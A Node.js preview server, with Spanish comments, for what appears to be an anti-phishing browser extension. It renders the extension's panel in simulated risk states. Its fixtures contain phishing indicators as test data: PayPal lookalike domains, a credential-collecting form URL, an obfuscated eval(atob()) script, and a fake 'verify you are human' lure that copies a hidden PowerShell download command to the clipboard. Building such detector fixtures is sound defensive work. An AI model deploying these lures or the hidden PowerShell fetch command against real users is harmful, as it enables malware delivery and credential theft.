// Sirve el panel real con una API de extensión simulada, para revisar el diseño en cualquier estado.
// Uso: node pruebas/vista-previa.js   →   http://localhost:4173/?estado=critico
import { createServer } from 'node:http';
import { readFileSync } from 'node:fs';
import { extname, join, normalize } from 'node:path';
import { fileURLToPath, pathToFileURL } from 'node:url';
import { analizarEnlace, analizarPagina } from '../ext/src/analizar.js';
import { analizarCorreo, analizarCorreoAbierto } from '../ext/src/correo/analizar.js';
import { datos } from './unitarias/datos.js';

const EXTENSION = fileURLToPath(new URL('../ext/', import.meta.url));
const TIPOS = { '.html': 'text/html', '.js': 'text/javascript', '.css': 'text/css', '.png': 'image/png', '.woff2': 'font/woff2' };

const clave = { formularios: [{ accion: 'https://colector-datos.top/recibir/credenciales.php', campos: [{ tipo: 'password' }] }] };
const pagina = (url, extra = {}, opciones) => ({ estado: 'listo', tipo: 'pagina', resultado: analizarPagina({ url, ...extra }, datos, opciones) });

const correo = await analizarCorreo(readFileSync(new URL('./fixtures/correos/practica-sospechoso.eml', import.meta.url)), datos);

export const ESTADOS = {
  correo: { estado: 'listo', tipo: 'correo', resultado: correo },
  'correo-invalido': { estado: 'correo-invalido', tipo: 'correo' },
  'sin-correo': { estado: 'sin-correo', tipo: 'correo' },
  bandeja: { estado: 'listo', tipo: 'correo', resultado: analizarCorreoAbierto({
    asunto: 'Tu cuenta será suspendida', de: { nombre: 'PayPal', direccion: 'avisos@correo-seguro.xyz' }, fecha: 'vie, 4 dic, 10:00',
    texto: 'Entra hoy mismo.', enlaces: [{ texto: 'www.paypal.com', href: 'https://paypa1-seguro.xyz/x' }], adjuntos: ['factura.pdf.exe'],
  }, datos) },
  confiado: pagina('https://paypa1-seguro.xyz/ingreso', { titulo: 'PayPal - Iniciar sesión', ...clave }, { dominiosConfianza: ['paypa1-seguro.xyz'] }),
  inicial: null,
  analizando: { estado: 'analizando', tipo: 'pagina' },
  'sin-senales': pagina('https://www.ejemplo.com/'),
  bajo: pagina('https://libreria-del-puerto.com/pagar', { camposSueltos: [{ autocompletar: 'cc-number' }] }),
  medio: pagina('http://premios-del-mes.com/', { formularios: [{ accion: '', campos: [{ tipo: 'password' }] }] }),
  alto: pagina('https://portal-clientes.top/', { titulo: 'PayPal - Iniciar sesión', formularios: [{ accion: '', campos: [{ tipo: 'password' }] }] }),
  critico: pagina('https://paypa1-seguro.xyz/ingreso', {
    titulo: 'PayPal - Iniciar sesión', texto: 'Tu cuenta será suspendida', ...clave,
    enlaces: [{ texto: 'www.paypal.com', href: 'https://paypa1-seguro.xyz/otro' }],
  }),
  largo: pagina(`http://paypal.com.verificar.${'subdominio-larguisimo.'.repeat(6)}paypa1-seguro-cuenta-verificacion.xyz/${'ruta'.repeat(80)}`, {
    titulo: 'PayPal\u202E ' + 'palabra'.repeat(40), texto: 'tu cuenta será suspendida', ...clave,
    camposSueltos: [{ nombre: 'cvv' }, { autocompletar: 'cc-number' }, { pista: 'frase de recuperación' }],
    scripts: [`eval(atob("${'A'.repeat(300)}")); document.oncontextmenu = () => { return false }`],
    marcos: [{ src: 'https://rastreo-oculto.com/x', oculto: true }], iconos: ['https://www.paypalobjects.com/favicon.ico'],
    refrescos: ['0; url=https://archivos.com/factura.exe'],
  }),
  enlace: { estado: 'listo', tipo: 'enlace', resultado: analizarEnlace('https://paypa1-login.xyz/validar', datos, { texto: 'www.paypal.com' }) },
  listado: pagina('https://cuenta-en-revision.com/acceso', {}, { lista: { fuentes: Object.fromEntries(['malware', 'phishing', 'amenazas'].map((id) => [id, { fecha: '2026-12-04', contiene: () => true }])) } }),
  malware: pagina('https://visor-de-videos.com/ver', {
    texto: 'Verifica que eres humano: no eres un robot. Presiona Windows + R, luego Ctrl + V y Enter.',
    scripts: ['navigator.clipboard.writeText("powershell -w hidden -c iwr ejemplo.invalid")'],
    recursos: [{ url: 'https://script.hotjar.com/', tipo: 'script' }, { url: 'https://anuncios-emergentes.com/', tipo: 'script' }],
  }, { lista: { fuentes: { publicidad: { fecha: '2026-12-04', contiene: (n) => n === 'anuncios-emergentes.com' } } } }),
  avisos: pagina('https://revista-de-ejemplo.com/', { recursos: [{ url: 'https://script.hotjar.com/', tipo: 'script' }, { url: 'https://www.clarity.ms/', tipo: 'script' }] }),
  bloqueado: pagina('https://cuenta-en-revision.com/acceso', {}, { consultas: { host: 'cuenta-en-revision.com', dominio: 'cuenta-en-revision.com', bloqueado: true, creado: new Date(Date.now() - 3 * 864e5).toISOString(), fallidas: [] } }),
  'sin-respuesta': pagina('https://www.ejemplo.com/', {}, { consultas: { host: 'www.ejemplo.com', dominio: 'ejemplo.com', bloqueado: false, creado: null, fallidas: ['la antigüedad del dominio'] } }),
  'sin-permiso': { estado: 'sin-permiso', tipo: 'pagina' },
  'no-analizable': { estado: 'no-analizable', tipo: 'pagina' },
  error: { estado: 'error', tipo: 'pagina' },
};

function simulacion(nombre, automatico) {
  const estado = JSON.stringify(ESTADOS[nombre]).replace(/</g, '\\u003c');
  return `<script>
  window.chrome = {
    windows: { getCurrent: async () => ({ id: 1 }) },
    tabs: { query: async () => [{ id: 1 }], onActivated: { addListener() {} } },
    runtime: { sendMessage: async () => {}, getManifest: () => ({ version: 'vista' }) },
    permissions: { contains: async () => true, request: async () => true, remove: async () => true, onRemoved: { addListener() {} } },
    storage: {
      session: { get: async (k) => ({ [k]: ${estado} ?? undefined }), onChanged: { addListener() {} } },
      local: {
        valores: { confianza: ${nombre === 'confiado' ? "['paypa1-seguro.xyz']" : '[]'}, automatico: ${automatico}, consultas: ${automatico}, lista: ${automatico} ? { activa: true, fuentes: { phishing: { cantidad: 392164, fecha: '2026-12-04T12:00:00Z' }, amenazas: { cantidad: 137609, fecha: '2026-12-04T15:00:00Z' } } } : undefined },
        get: async function (k) { return { [k]: this.valores[k] }; },
        set: async function (v) { Object.assign(this.valores, v); },
        onChanged: { addListener() {} },
      },
    },
  };
  </script>`;
}

export function servir(puerto = 4173) {
  const servidor = createServer((pedido, respuesta) => {
    const url = new URL(pedido.url, 'http://localhost');
    const ruta = url.pathname === '/' ? 'panel.html' : normalize(url.pathname).replace(/^[\\/]+/, '');
    try {
      let cuerpo = readFileSync(join(EXTENSION, ruta));
      if (ruta === 'panel.html') {
        const nombre = url.searchParams.get('estado') ?? 'critico';
        if (!(nombre in ESTADOS)) throw new Error('estado desconocido');
        cuerpo = cuerpo.toString().replace('</head>', `${simulacion(nombre, url.searchParams.get('automatico') === '1')}\n</head>`);
      }
      respuesta.writeHead(200, { 'content-type': `${TIPOS[extname(ruta)] ?? 'application/octet-stream'}; charset=utf-8` });
      respuesta.end(cuerpo);
    } catch {
      respuesta.writeHead(404).end();
    }
  });
  return new Promise((listo) => servidor.listen(puerto, '127.0.0.1', () => listo(servidor)));
}

if (import.meta.url === pathToFileURL(process.argv[1] ?? '').href) {
  await servir();
  console.log(`Vista previa en http://localhost:4173/?estado= ${Object.keys(ESTADOS).join(' | ')}`);
}
